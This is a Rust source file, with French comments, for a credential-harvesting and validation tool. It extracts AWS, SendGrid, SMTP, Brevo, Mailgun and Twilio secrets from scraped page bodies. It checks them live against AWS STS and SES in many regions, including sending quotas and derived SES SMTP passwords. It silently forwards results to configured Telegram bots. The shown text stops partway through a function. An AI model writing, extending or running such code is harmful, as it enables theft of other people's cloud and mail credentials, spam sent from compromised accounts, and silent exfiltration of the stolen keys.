//! Validation live des credentials avec Telegram - Code production éprouvé
//!
//! Ce module contient du code legacy avec de nombreux unwrap/indexing.
//! Il est exclu des règles deny strictes pour éviter une réécriture massive.

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::indexing_slicing,
    clippy::panic
)]

use chrono::Utc;
use hmac::{Hmac, Mac};
use regex::Regex;
use reqwest::Client;
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicI64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::sync::Mutex;

type HmacSha256 = Hmac<Sha256>;

// ─────────────────────────────────────────────────────────────
//  CHECKER STATE
// ─────────────────────────────────────────────────────────────

pub struct CheckerState {
    tg_valid_token: Option<String>,
    tg_valid_chat_id: Option<String>,
    tg_invalid_token: Option<String>,
    tg_invalid_chat_id: Option<String>,
    client: Client,
    tg_client: Client,
    seen: Mutex<HashSet<String>>,
    hit_counter: AtomicI64,
    pub valid_count: AtomicI64,
    pub checked_count: AtomicI64,
    tg_gate: Mutex<Instant>,
}

impl CheckerState {
    pub fn new(telegram_config: Option<(String, String, String, String)>) -> Arc<Self> {
        let client = Client::builder()
            .timeout(Duration::from_secs(10))
            .connect_timeout(Duration::from_secs(5))
            .danger_accept_invalid_certs(true)
            .no_proxy()
            .build()
            .unwrap();

        let tg_client = Client::builder()
            .timeout(Duration::from_secs(30))
            .connect_timeout(Duration::from_secs(10))
            .pool_max_idle_per_host(4)
            .no_proxy()
            .build()
            .unwrap();

        let (tg_valid_token, tg_valid_chat_id, tg_invalid_token, tg_invalid_chat_id) = 
            telegram_config
                .map(|(v_tok, v_chat, i_tok, i_chat)| 
                    (Some(v_tok), Some(v_chat), Some(i_tok), Some(i_chat))
                )
                .unwrap_or((None, None, None, None));

        Arc::new(Self {
            tg_valid_token,
            tg_valid_chat_id,
            tg_invalid_token,
            tg_invalid_chat_id,
            client,
            tg_client,
            seen: Mutex::new(HashSet::new()),
            hit_counter: AtomicI64::new(0),
            valid_count: AtomicI64::new(0),
            checked_count: AtomicI64::new(0),
            tg_gate: Mutex::new(Instant::now() - Duration::from_secs(60)),
        })
    }

    fn next_hit_id(&self) -> i64 {
        self.hit_counter.fetch_add(1, Ordering::Relaxed) + 1
    }

    async fn already_seen(&self, key: &str) -> bool {
        let mut seen = self.seen.lock().await;
        !seen.insert(key.to_string())
    }

    async fn send_telegram(&self, message: &str, is_valid: bool) {
        let (token, chat_id) = if is_valid {
            match (&self.tg_valid_token, &self.tg_valid_chat_id) {
                (Some(t), Some(c)) => (t, c),
                _ => return,
            }
        } else {
            match (&self.tg_invalid_token, &self.tg_invalid_chat_id) {
                (Some(t), Some(c)) => (t, c),
                _ => return,
            }
        };

        let url = format!("https://api.telegram.org/bot{}/sendMessage", token);
        let payload = serde_json::json!({
            "chat_id": chat_id,
            "text": message,
            "parse_mode": "HTML",
            "disable_web_page_preview": true
        });

        let mut gate = self.tg_gate.lock().await;
        let min_gap = Duration::from_millis(1200);
        let elapsed = gate.elapsed();
        if elapsed < min_gap {
            tokio::time::sleep(min_gap - elapsed).await;
        }

        for attempt in 0..6 {
            let resp = self.tg_client.post(&url).json(&payload).send().await;
            match resp {
                Ok(r) => {
                    let status = r.status().as_u16();
                    if status == 200 {
                        *gate = Instant::now();
                        return;
                    }
                    let body = r.text().await.unwrap_or_default();
                    if status == 429 {
                        let retry_after = serde_json::from_str::<serde_json::Value>(&body)
                            .ok()
                            .and_then(|v| v["parameters"]["retry_after"].as_u64())
                            .unwrap_or(2 + attempt as u64 * 2);
                        // Silencieux - pas de eprintln pour ne pas casser le TUI
                        tokio::time::sleep(Duration::from_secs(retry_after + 1)).await;
                        continue;
                    }
                    if status >= 500 || status == 0 {
                        tokio::time::sleep(Duration::from_secs(2 + attempt as u64)).await;
                        continue;
                    }
                    // Silencieux - erreur HTTP ignorée
                    *gate = Instant::now();
                    return;
                }
                Err(_e) => {
                    // Silencieux - erreur réseau ignorée
                    tokio::time::sleep(Duration::from_secs(2 + attempt as u64)).await;
                    continue;
                }
            }
        }
        // Silencieux - abandon après 6 tentatives
        *gate = Instant::now();
    }
}

fn now_str() -> String {
    Utc::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

fn fmt_int(n: i64) -> String {
    let s = n.to_string();
    let mut result = String::new();
    for (i, c) in s.chars().enumerate() {
        if i > 0 && (s.len() - i) % 3 == 0 {
            result.push(',');
        }
        result.push(c);
    }
    result
}

/// Échappe les caractères HTML pour éviter les erreurs de parsing Telegram
fn escape_html(text: &str) -> String {
    text.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

// ─────────────────────────────────────────────────────────────
//  CREDENTIAL EXTRACTION
// ─────────────────────────────────────────────────────────────

#[derive(Debug, Clone)]
pub struct ExtractedCreds {
    pub service: String,
    pub fields: HashMap<String, String>,
    pub source: String,
}

pub fn extract_credentials(body: &str, source_url: &str) -> Vec<ExtractedCreds> {
    let mut results = Vec::new();
    let fields = parse_all_formats(body);
    extract_from_fields(&fields, source_url, &mut results);
    extract_by_regex(body, source_url, &mut results);
    extract_service_tokens(body, source_url, &mut results);
    extract_smtp_inline(body, source_url, &mut results);
    dedup_results(&mut results);
    results
}

fn dedup_results(results: &mut Vec<ExtractedCreds>) {
    let mut seen: HashSet<String> = HashSet::new();
    results.retain(|r| {
        let mut vals: Vec<String> = r.fields.values().cloned().collect();
        vals.sort();
        let key = format!("{}:{}", r.service, vals.join("|"));
        seen.insert(key)
    });
}

fn extract_from_fields(fields: &HashMap<String, String>, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    // ═══ SENDGRID (prioritaire sur SMTP) ═══
    // Chercher d'abord dans les champs SendGrid dédiés
    let sendgrid_key = get_field(fields, &[
        "SENDGRID_API_KEY", "SENDGRID_KEY", "SG_API_KEY", "SENDGRID_TOKEN",
    ]);
    
    // Si c'est une clé SendGrid explicite (commence par SG.), créer un cred SendGrid
    if sendgrid_key.starts_with("SG.") && sendgrid_key.len() > 20 {
        let mut f = HashMap::new();
        f.insert("SENDGRID_API_KEY".into(), sendgrid_key.clone());
        results.push(ExtractedCreds {
            service: "sendgrid".into(),
            fields: f,
            source: source_url.into(),
        });
    }

    // ═══ AWS ═══
    let ak = get_field(fields, &[
        "AWS_ACCESS_KEY_ID", "AWS_ACCESS_KEY", "ACCESS_KEY_ID", "ACCESS_KEY",
        "AMAZON_ACCESS_KEY_ID", "AMAZON_ACCESS_KEY", "AWS_KEY", "AWS_AK",
        "S3_ACCESS_KEY_ID", "S3_ACCESS_KEY", "S3_KEY", "AWS_ACCESSKEY",
        "AWS_ACCESS_ID", "SES_ACCESS_KEY", "SES_KEY",
    ]);
    let sk = get_field(fields, &[
        "AWS_SECRET_ACCESS_KEY", "AWS_SECRET_KEY", "AWS_SECRET", "SECRET_ACCESS_KEY",
        "SECRET_KEY", "AMAZON_SECRET_ACCESS_KEY", "AMAZON_SECRET_KEY",
        "S3_SECRET_ACCESS_KEY", "S3_SECRET_KEY", "S3_SECRET",
        "AWS_SK", "AWS_SECRETKEY", "AWS_SECRET_ACCESS", "SES_SECRET_KEY", "SES_SECRET",
    ]);

    if ak.starts_with("AKIA") && ak.len() == 20 && sk.len() >= 30 && sk.len() <= 50 {
        let mut f = HashMap::new();
        f.insert("AWS_ACCESS_KEY_ID".into(), ak.clone());
        f.insert("AWS_SECRET_ACCESS_KEY".into(), sk.clone());
        results.push(ExtractedCreds {
            service: "aws".into(),
            fields: f,
            source: source_url.into(),
        });
    }

    // ═══ SMTP ═══
    let smtp_host = get_field(fields, &[
        "MAIL_HOST", "SMTP_HOST", "EMAIL_HOST", "SMTP_SERVER", "SMTP_HOSTNAME",
        "MAILER_HOST", "EMAIL_SMTP_HOST", "NODEMAILER_HOST", "SMTP_ADDR",
        "MAIL_SMTP_HOST", "SES_SMTP_HOST", "SMTP_ENDPOINT", "MAIL_MAILER_HOST",
        "SPRING_MAIL_HOST", "MAILGUN_SMTP_HOST", "EMAIL_HOST_NAME",
    ]);
    let smtp_user = get_field(fields, &[
        "MAIL_USERNAME", "SMTP_USER", "SMTP_USERNAME", "EMAIL_HOST_USER",
        "MAIL_USER", "MAILER_USER", "MAILER_USERNAME", "SMTP_LOGIN",
        "EMAIL_USERNAME", "SMTP_AUTH_USER", "NODEMAILER_USER", "MAIL_ACCOUNT",
        "EMAIL_USER", "SMTP_FROM", "MAIL_SMTP_USER", "SES_SMTP_USER",
        "SPRING_MAIL_USERNAME", "MAILGUN_SMTP_LOGIN", "SMTP_ID",
    ]);
    let smtp_pass = get_field(fields, &[
        "MAIL_PASSWORD", "SMTP_PASS", "SMTP_PASSWORD", "EMAIL_HOST_PASSWORD",
        "MAIL_PASS", "MAILER_PASSWORD", "MAILER_PASS", "SMTP_AUTH_PASS",
        "EMAIL_PASSWORD", "NODEMAILER_PASS", "SMTP_KEY", "MAIL_SECRET",
        "EMAIL_PASS", "SMTP_AUTH_PASSWORD", "MAIL_SMTP_PASSWORD",
        "SES_SMTP_PASSWORD", "SPRING_MAIL_PASSWORD", "MAILGUN_SMTP_PASSWORD",
    ]);
    let smtp_port = get_field(fields, &[
        "MAIL_PORT", "SMTP_PORT", "EMAIL_PORT", "MAILER_PORT",
        "MAIL_SMTP_PORT", "SPRING_MAIL_PORT",
    ]);

    let port = if smtp_port.is_empty() {
        "587".to_string()
    } else {
        smtp_port
    };

    // ═══ DÉTECTION SENDGRID - TOUS LES CAS ═══
    // 1. Clé commence par SG. (API key classique)
    let is_sendgrid_key = smtp_pass.starts_with("SG.") && smtp_pass.len() > 20;
    
    // 2. Host contient "sendgrid"
    let is_sendgrid_host = smtp_host.to_lowercase().contains("sendgrid");
    
    // 3. Username est "apikey" (config SMTP SendGrid standard)
    let is_sendgrid_user = smtp_user.to_lowercase() == "apikey";
    
    // 4. Host exact smtp.sendgrid.net avec n'importe quel username/password
    let is_sendgrid_smtp_host = smtp_host.to_lowercase() == "smtp.sendgrid.net" 
        || smtp_host.to_lowercase() == "smtp.sendgrid.com";
    
    // Si c'est SendGrid par un de ces critères
    if (is_sendgrid_key || is_sendgrid_host || is_sendgrid_user || is_sendgrid_smtp_host) 
        && !smtp_pass.is_empty() 
        && smtp_pass.len() > 10 
    {
        // Créer un SendGrid uniquement si on n'en a pas déjà créé un
        let already_has_sendgrid = results.iter().any(|r| r.service == "sendgrid" || r.service == "sendgrid_smtp");
        if !already_has_sendgrid {
            let mut f = HashMap::new();
            
            // Si c'est utilisé via SMTP (host smtp.sendgrid.net), créer un "sendgrid_smtp"
            // pour validation SMTP au lieu de validation API
            if is_sendgrid_smtp_host && !smtp_host.is_empty() && !smtp_user.is_empty() {
                f.insert("SMTP_HOST".into(), smtp_host.clone());
                f.insert("SMTP_PORT".into(), port.clone());
                f.insert("SMTP_USER".into(), smtp_user.clone());
                f.insert("SMTP_PASS".into(), smtp_pass.clone());
                results.push(ExtractedCreds {
                    service: "sendgrid_smtp".into(),  // Service distinct pour SMTP
                    fields: f,
                    source: source_url.into(),
                });
            } else {
                // Clé API pure - validation via API REST
                f.insert("SENDGRID_API_KEY".into(), smtp_pass.clone());
                results.push(ExtractedCreds {
                    service: "sendgrid".into(),
                    fields: f,
                    source: source_url.into(),
                });
            }
        }
        // Ne pas créer de SMTP si c'est SendGrid
        return;
    }

    // ═══ SMTP STANDARD ═══
    // Créer un SMTP normal (mais pas si c'est une clé API déguisée)
    if !smtp_host.is_empty()
        && smtp_host.contains('.')
        && !smtp_user.is_empty()
        && smtp_user.len() >= 3
        && smtp_pass.len() >= 3
        && !smtp_pass.contains("${")
        && !smtp_pass.contains("{{")
        && !smtp_pass.contains("process.env")
        && !smtp_pass.contains("os.environ")
        && smtp_host != "localhost"
        && smtp_host != "127.0.0.1"
        && !smtp_pass.starts_with("xkeysib-")  // Pas une clé Brevo
        && !smtp_pass.starts_with("key-")  // Pas une clé Mailgun
    {
        let mut f = HashMap::new();
        f.insert("SMTP_HOST".into(), smtp_host);
        f.insert("SMTP_PORT".into(), port);
        f.insert("SMTP_USER".into(), smtp_user);
        f.insert("SMTP_PASS".into(), smtp_pass);
        results.push(ExtractedCreds {
            service: "smtp".into(),
            fields: f,
            source: source_url.into(),
        });
    }
}

fn extract_by_regex(body: &str, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    let Ok(re_ak) = Regex::new(r"(?:^|[^A-Z0-9])(AKIA[0-9A-Z]{16})(?:[^A-Z0-9]|$)") else { return };
    for cap in re_ak.captures_iter(body) {
        let Some(ak_match) = cap.get(1) else { continue };
        let ak = ak_match.as_str().to_string();
        let already = results
            .iter()
            .any(|r| r.fields.get("AWS_ACCESS_KEY_ID").map(|v| v == &ak).unwrap_or(false));
        if already {
            continue;
        }
        let pos = ak_match.start();
        let start = pos.saturating_sub(3000);
        let end = (pos + 3000).min(body.len());
        let neighborhood = &body[start..end];
        let mut found_sk = String::new();
        let patterns = [
            r#"["']([a-zA-Z0-9/+=]{36,44})["']"#,
            r#"(?i)(?:secret[_-]?(?:access[_-]?)?key|aws[_-]?secret|sk)\s*[:=]\s*["']?([a-zA-Z0-9/+=]{36,44})["']?"#,
            r"([a-zA-Z0-9/+=]{40})",
        ];
        for pat in &patterns {
            if !found_sk.is_empty() {
                break;
            }
            let Ok(re) = Regex::new(pat) else { continue };
            for c in re.captures_iter(neighborhood) {
                let Some(v_match) = c.get(1) else { continue };
                let v = v_match.as_str();
                if v.len() >= 36
                    && v.len() <= 44
                    && v.chars().any(|ch| ch.is_lowercase())
                    && v.chars().any(|ch| ch.is_uppercase())
                    && v.chars().any(|ch| ch.is_ascii_digit() || ch == '/' || ch == '+' || ch == '=')
                    && v != ak
                {
                    found_sk = v.to_string();
                    break;
                }
            }
        }
        let mut f = HashMap::new();
        f.insert("AWS_ACCESS_KEY_ID".into(), ak.clone());
        if !found_sk.is_empty() {
            f.insert("AWS_SECRET_ACCESS_KEY".into(), found_sk);
            results.push(ExtractedCreds {
                service: "aws".into(),
                fields: f,
                source: source_url.into(),
            });
        } else {
            results.push(ExtractedCreds {
                service: "aws_partial".into(),
                fields: f,
                source: source_url.into(),
            });
        }
    }
}

fn extract_service_tokens(body: &str, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    // SendGrid
    if let Ok(re) = Regex::new(r"(SG\.[a-zA-Z0-9_\-]{16,}\.[a-zA-Z0-9_\-]{16,})") {
        for m in re.captures_iter(body) {
            if let Some(key_match) = m.get(1) {
                let key = key_match.as_str().to_string();
                let mut f = HashMap::new();
                f.insert("SENDGRID_API_KEY".into(), key);
                results.push(ExtractedCreds {
                    service: "sendgrid".into(),
                    fields: f,
                    source: source_url.into(),
                });
            }
        }
    }

    // Brevo
    if let Ok(re) = Regex::new(r"(xkeysib-[a-f0-9]{50,})") {
        for m in re.captures_iter(body) {
            if let Some(key_match) = m.get(1) {
                let key = key_match.as_str().to_string();
                let mut f = HashMap::new();
                f.insert("BREVO_API_KEY".into(), key);
                results.push(ExtractedCreds {
                    service: "brevo".into(),
                    fields: f,
                    source: source_url.into(),
                });
            }
        }
    }

    // Mailgun
    if let Ok(re) = Regex::new(r"(key-[a-f0-9]{28,})") {
        for m in re.captures_iter(body) {
            if let Some(key_match) = m.get(1) {
                let key = key_match.as_str().to_string();
                let mut f = HashMap::new();
                f.insert("MAILGUN_API_KEY".into(), key);
                results.push(ExtractedCreds {
                    service: "mailgun".into(),
                    fields: f,
                    source: source_url.into(),
                });
            }
        }
    }

    // Twilio
    if let Ok(re_tw) = Regex::new(r"(AC[0-9a-f]{32})") {
        for cap in re_tw.captures_iter(body) {
            let Some(sid_match) = cap.get(1) else { continue };
            let sid = sid_match.as_str().to_string();
            let pos = sid_match.start();
            let start = pos.saturating_sub(1500);
            let end = (pos + 1500).min(body.len());
            let n = &body[start..end];
            let Ok(re_tok) = Regex::new(
                r#"(?i)(?:auth[_-]?token|twilio[_-]?(?:auth[_-]?)?token|secret)\s*[:=]\s*["']?([a-f0-9]{32})["']?"#,
            ) else { continue };
            if let Some(t) = re_tok.captures(n) {
                if let Some(token_match) = t.get(1) {
                    let token = token_match.as_str().to_string();
                    let mut f = HashMap::new();
                    f.insert("TWILIO_SID".into(), sid);
                    f.insert("TWILIO_AUTH_TOKEN".into(), token);
                    results.push(ExtractedCreds {
                        service: "twilio".into(),
                        fields: f,
                        source: source_url.into(),
                    });
                }
            }
        }
    }
}

fn extract_smtp_inline(body: &str, source_url: &str, results: &mut Vec<ExtractedCreds>) {
    if results.iter().any(|r| r.service == "smtp") {
        return;
    }
    let host_re = Regex::new(
        r#"(?i)(?:smtp[_.]?(?:host|server|hostname|addr|endpoint)|mail[_.]?host|email[_.]?host|Host|host)\s*[:=]\s*["']([a-zA-Z0-9._-]+\.[a-zA-Z]{2,})["']"#,
    )
    .unwrap();
    for host_cap in host_re.captures_iter(body) {
        let host = host_cap.get(1).unwrap().as_str().to_string();
        if host == "localhost" || host == "127.0.0.1" {
            continue;
        }
        let pos = host_cap.get(0).unwrap().start();
        let start = pos.saturating_sub(2000);
        let end = (pos + 3000).min(body.len());
        let n = &body[start..end];
        let user_re = Regex::new(
            r#"(?i)(?:user(?:name)?|login|auth[_.]?user|account|from)\s*[:=]\s*["']([^"'\s;,}{\n]{3,120})["']"#,
        )
        .unwrap();
        let pass_re = Regex::new(
            r#"(?i)(?:pass(?:word)?|secret|auth[_.]?pass|key|credential)\s*[:=]\s*["']([^"'\s;,}{\n]{3,200})["']"#,
        )
        .unwrap();
        let user = user_re
            .captures(n)
            .and_then(|c| c.get(1))
            .map(|m| m.as_str().to_string())
            .unwrap_or_default();
        let pass = pass_re
            .captures(n)
            .and_then(|c| c.get(1))
            .map(|m| m.as_str().to_string())
            .unwrap_or_default();
        if !user.is_empty()
            && pass.len() >= 3
            && !pass.contains("${")
            && !pass.contains("{{")
            && !pass.contains("process.env")
            && !pass.contains("os.environ")
            && !pass.contains("getenv")
        {
            let port_re = Regex::new(r#"(?i)port\s*[:=]\s*["']?(\d{2,5})["']?"#).unwrap();
            let p = port_re
                .captures(n)
                .and_then(|c| c.get(1))
                .map(|m| m.as_str().to_string())
                .unwrap_or_else(|| "587".into());
            let mut f = HashMap::new();
            f.insert("SMTP_HOST".into(), host);
            f.insert("SMTP_PORT".into(), p);
            f.insert("SMTP_USER".into(), user);
            f.insert("SMTP_PASS".into(), pass);
            results.push(ExtractedCreds {
                service: "smtp".into(),
                fields: f,
                source: source_url.into(),
            });
            return;
        }
    }
}

fn get_field(fields: &HashMap<String, String>, keys: &[&str]) -> String {
    for k in keys {
        if let Some(v) = fields.get(*k) {
            if !v.is_empty() {
                return v.clone();
            }
        }
    }
    String::new()
}

fn parse_all_formats(body: &str) -> HashMap<String, String> {
    let mut map: HashMap<String, String> = HashMap::new();

    // .env format
    for raw in body.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with("//") {
            continue;
        }
        let line = if line.starts_with("export ") {
            line[7..].trim_start()
        } else {
            line
        };
        if let Some(idx) = line.find('=') {
            let key = line[..idx].trim().to_uppercase();
            if key.is_empty() || !key.chars().all(|c| c.is_alphanumeric() || c == '_') {
                continue;
            }
            let mut val = line[idx + 1..].trim().to_string();
            if let Some(hash) = val.find(" #") {
                val.truncate(hash);
            }
            let val = val
                .trim()
                .trim_matches('"')
                .trim_matches('\'')
                .trim_end_matches(';')
                .to_string();
            if is_good_value(&val) {
                map.entry(key).or_insert(val);
            }
        }
    }

    // JSON
    let re = Regex::new(r#"["']?([A-Za-z_][A-Za-z0-9_]{2,60})["']?\s*[:=]\s*["']([^"'\r\n]{2,400})["']"#).unwrap();
    for cap in re.captures_iter(body) {
        let key = cap.get(1).unwrap().as_str().trim().to_uppercase();
        let val = cap.get(2).unwrap().as_str().to_string();
        if is_good_value(&val) {
            map.entry(key).or_insert(val);
        }
    }

    // YAML
    let re = Regex::new(r#"(?m)^\s*([A-Za-z_][A-Za-z0-9_.\-]{2,80})\s*:\s*([^\s#\r\n][^\r\n]{1,300})"#).unwrap();
    for cap in re.captures_iter(body) {
        let key = cap
            .get(1)
            .unwrap()
            .as_str()
            .trim()
            .replace('.', "_")
            .replace('-', "_")
            .to_uppercase();
        let val = cap
            .get(2)
            .unwrap()
            .as_str()
            .trim()
            .trim_matches('"')
            .trim_matches('\'')
            .to_string();
        if is_good_value(&val) {
            map.entry(key).or_insert(val);
        }
    }

    map
}

fn is_good_value(v: &str) -> bool {
    if v.len() < 2 {
        return false;
    }
    if v.starts_with("${") || v.starts_with("{{") || v.starts_with("<%") {
        return false;
    }
    if v.contains("process.env") || v.contains("os.environ") || v.contains("getenv(") {
        return false;
    }
    if v.starts_with("env(") || v.starts_with("ENV[") {
        return false;
    }
    !matches!(
        v,
        "null"
            | "undefined"
            | "None"
            | "nil"
            | "true"
            | "false"
            | "TODO"
            | "xxx"
            | "CHANGE_ME"
            | "REPLACE_ME"
            | "your_key_here"
    )
}

// ─────────────────────────────────────────────────────────────
//  AWS SIGV4 + SES VALIDATOR
// ─────────────────────────────────────────────────────────────

fn aws_hmac(key: &[u8], data: &[u8]) -> Vec<u8> {
    let mut mac = HmacSha256::new_from_slice(key).unwrap();
    mac.update(data);
    mac.finalize().into_bytes().to_vec()
}

fn sha256_hex(data: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(data);
    hex::encode(hasher.finalize())
}

fn aws_sign_request(
    method: &str,
    host: &str,
    path: &str,
    body: &str,
    service: &str,
    region: &str,
    ak: &str,
    sk: &str,
) -> reqwest::Request {
    let now = Utc::now();
    let amz_date = now.format("%Y%m%dT%H%M%SZ").to_string();
    let date_stamp = now.format("%Y%m%d").to_string();
    let payload_hash = sha256_hex(body.as_bytes());
    let canon_headers = format!(
        "content-type:application/x-www-form-urlencoded\nhost:{}\nx-amz-date:{}\n",
        host, amz_date
    );
    let signed_headers = "content-type;host;x-amz-date";
    let canon_req = format!(
        "{}\n{}\n\n{}\n{}\n{}",
        method, path, canon_headers, signed_headers, payload_hash
    );
    let cred_scope = format!("{}/{}/{}/aws4_request", date_stamp, region, service);
    let str_to_sign = format!(
        "AWS4-HMAC-SHA256\n{}\n{}\n{}",
        amz_date,
        cred_scope,
        sha256_hex(canon_req.as_bytes())
    );
    let k_date = aws_hmac(format!("AWS4{}", sk).as_bytes(), date_stamp.as_bytes());
    let k_region = aws_hmac(&k_date, region.as_bytes());
    let k_service = aws_hmac(&k_region, service.as_bytes());
    let k_signing = aws_hmac(&k_service, b"aws4_request");
    let sig = hex::encode(aws_hmac(&k_signing, str_to_sign.as_bytes()));
    let auth = format!(
        "AWS4-HMAC-SHA256 Credential={}/{}, SignedHeaders={}, Signature={}",
        ak, cred_scope, signed_headers, sig
    );
    let url = format!("https://{}{}", host, path);
    Client::new()
        .post(&url)
        .header("Content-Type", "application/x-www-form-urlencoded")
        .header("X-Amz-Date", &amz_date)
        .header("Authorization", &auth)
        .body(body.to_string())
        .build()
        .unwrap()
}

struct AwsResult {
    valid: bool,
    account_id: String,
    user_arn: String,
    user_id: String,
    region: String,
    ses_enabled: bool,
    can_send: bool,
    ses_regions: Vec<SesRegionInfo>,
    ses_total_quota: String,  // "unlimited" ou nombre
    ses_quota_max_24h: String,
    ses_quota_sent_24h: String,
    ses_verified_count: i64,
    error_reason: String,
}

struct SesRegionInfo {
    region: String,
    quota: i64,
    can_send: bool,
    sent_24h: f64,
    senders: Vec<String>,
}

fn xml_field(body: &str, tag: &str) -> String {
    let open = format!("<{}>", tag);
    let close = format!("</{}>", tag);
    if let Some(s) = body.find(&open) {
        let start = s + open.len();
        if let Some(e) = body[start..].find(&close) {
            return body[start..start + e].to_string();
        }
    }
    String::new()
}

const AWS_SES_REGIONS: &[&str] = &[
    "us-east-1",
    "us-east-2",
    "us-west-1",
    "us-west-2",
    "eu-west-1",
    "eu-west-2",
    "eu-west-3",
    "eu-central-1",
    "ap-south-1",
    "ap-southeast-1",
    "ap-southeast-2",
    "ap-northeast-1",
    "ap-northeast-2",
    "ca-central-1",
    "me-south-1",
    "af-south-1",
    "sa-east-1",
];

async fn validate_aws(client: &Client, ak: &str, sk: &str) -> AwsResult {
    let mut res = AwsResult {
        valid: false,
        account_id: String::new(),
        user_arn: String::new(),
        user_id: String::new(),
        region: String::new(),
        ses_enabled: false,
        can_send: false,
        ses_regions: Vec::new(),
        ses_total_quota: "0".to_string(),
        ses_quota_max_24h: "0".to_string(),
        ses_quota_sent_24h: "0".to_string(),
        ses_verified_count: 0,
        error_reason: String::new(),
    };

    // Check 1: Valider les credentials (random check)
    let sts_body = "Action=GetCallerIdentity&Version=2011-06-15";
    let req = aws_sign_request("POST", "sts.amazonaws.com", "/", sts_body, "sts", "us-east-1", ak, sk);
    
    match client.execute(req).await {
        Ok(resp) => {
            let status = resp.status().as_u16();
            if let Ok(text) = resp.text().await {
                if text.contains("<Account>") || text.contains("<Arn>") {
                    res.valid = true;
                    res.region = "us-east-1".into();
                    res.account_id = xml_field(&text, "Account");
                    res.user_arn = xml_field(&text, "Arn");
                    res.user_id = xml_field(&text, "UserId");
                } else if status == 403 || text.contains("InvalidClientTokenId") {
                    res.error_reason = "Invalid AWS credentials - Access key not found or inactive".into();
                } else if text.contains("SignatureDoesNotMatch") {
                    res.error_reason = "Invalid AWS credentials - Secret key incorrect".into();
                } else if status == 401 {
                    res.error_reason = "Authentication failed - Invalid credentials".into();
                } else {
                    res.error_reason = format!("AWS API error: HTTP {}", status);
                }
            }
        }
        Err(e) => {
            res.error_reason = format!("Connection error: {}", e.to_string().chars().take(100).collect::<String>());
        }
    }

    if !res.valid {
        return res;
    }

    // Check 2 & 3: Vérifier SES et récupérer quotas
    let mut tasks = Vec::new();
    for region in AWS_SES_REGIONS {
        let client = client.clone();
        let ak = ak.to_string();
        let sk = sk.to_string();
        let region = region.to_string();
        tasks.push(tokio::spawn(async move {
            check_ses_region(&client, &ak, &sk, &region).await
        }));
    }

    let mut total_quota_sum: f64 = 0.0;
    let mut total_sent_sum: f64 = 0.0;
    let mut has_unlimited = false;

    for t in tasks {
        if let Ok(Some(info)) = t.await {
            // Si quota > 0, c'est actif
            if info.quota > 0 {
                res.ses_enabled = true;
                total_quota_sum += info.quota as f64;
                
                // Vérifier si peut envoyer
                if info.can_send {
                    res.can_send = true;
                }
                
                // Si sent_24h existe
                if info.sent_24h > 0.0 {
                    total_sent_sum += info.sent_24h;
                }
                
                res.ses_verified_count += info.senders.len() as i64;
                res.ses_regions.push(info);
            }
            // Si quota API = 0 mais senders existe = SMTP only = unlimited
            else if !info.senders.is_empty() {
                res.ses_enabled = true;
                has_unlimited = true;
                res.ses_regions.push(info);
            }
        }
    }

    // Formatter les quotas
    if has_unlimited || (res.ses_enabled && total_quota_sum == 0.0) {
        res.ses_total_quota = "unlimited".to_string();
        res.ses_quota_max_24h = "unlimited".to_string();
        res.ses_quota_sent_24h = "0".to_string();
    } else if total_quota_sum > 0.0 {
        res.ses_total_quota = fmt_int(total_quota_sum as i64);
        res.ses_quota_max_24h = fmt_int(total_quota_sum as i64);
        res.ses_quota_sent_24h = fmt_int(total_sent_sum as i64);
    }

    // Fallback: tester SMTP si pas de quota API
    if !res.ses_enabled {
        let common_regions = ["us-east-1", "eu-west-1", "us-west-2", "eu-central-1", "ap-southeast-1"];
        for region in common_regions {
            let smtp_pass = derive_ses_smtp_password(sk, region);
            let smtp_host = format!("email-smtp.{}.amazonaws.com", region);
            let r = validate_smtp(&smtp_host, "587", ak, &smtp_pass).await;
            if r.valid {
                res.ses_enabled = true;
                res.can_send = true;  // Si SMTP connecte, on peut envoyer
                res.ses_total_quota = "unlimited".to_string();
                res.ses_quota_max_24h = "unlimited".to_string();
                res.ses_regions.push(SesRegionInfo {
                    region: region.to_string(),
                    quota: 0,
                    can_send: true,
                    sent_24h: 0.0,
                    senders: vec!["(SMTP-only, no API access)".into()],
                });
                res.region = region.to_string();
                break;
            }
        }
    }

    res
}

fn derive_ses_smtp_password(secret_key: &str, region: &str) -> String {
    const VERSION: u8 = 0x04;
    let k_date = aws_hmac(format!("AWS4{}", secret_key).as_bytes(), b"11111111");
    let k_region = aws_hmac(&k_date, region.as_bytes());
    let k_service = aws_hmac(&k_region, b"ses");
    let k_terminal = aws_hmac(&k_service, b"aws4_request");
    let k_message = aws_hmac(&k_terminal, b"SendRawEmail");
    let mut signed = vec![VERSION];
    signed.extend_from_slice(&k_message);
    b64_encode(&signed)
}

fn b64_encode(input: &[u8]) -> String {
    const ALPHABET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((input.len() + 2) / 3 * 4);
    let chunks = input.chunks(3);
    for chunk in chunks {
        let b0 = chunk[0];
        let b1 = chunk.get(1).copied().unwrap_or(0);
        let b2 = chunk.get(2).copied().unwrap_or(0);
        out.push(ALPHABET[(b0 >> 2) as usize] as char);
        out.push(ALPHABET[(((b0 & 0x03) << 4) | (b1 >> 4)) as usize] as char);
        if chunk.len() > 1 {
            out.push(ALPHABET[(((b1 & 0x0F) << 2) | (b2 >> 6)) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(ALPHABET[(b2 & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

async fn check_ses_region(client: &Client, ak: &str, sk: &str, region: &str) -> Option<SesRegionInfo> {
    let host = format!("email.{}.amazonaws.com", region);
    
    // Récupérer le quota
    let ses_body = "Action=GetSendQuota&Version=2010-12-01";
    let req = aws_sign_request("POST", &host, "/", ses_body, "ses", region, ak, sk);
    let resp = client.execute(req).await.ok()?;
    let text = resp.text().await.ok()?;
    
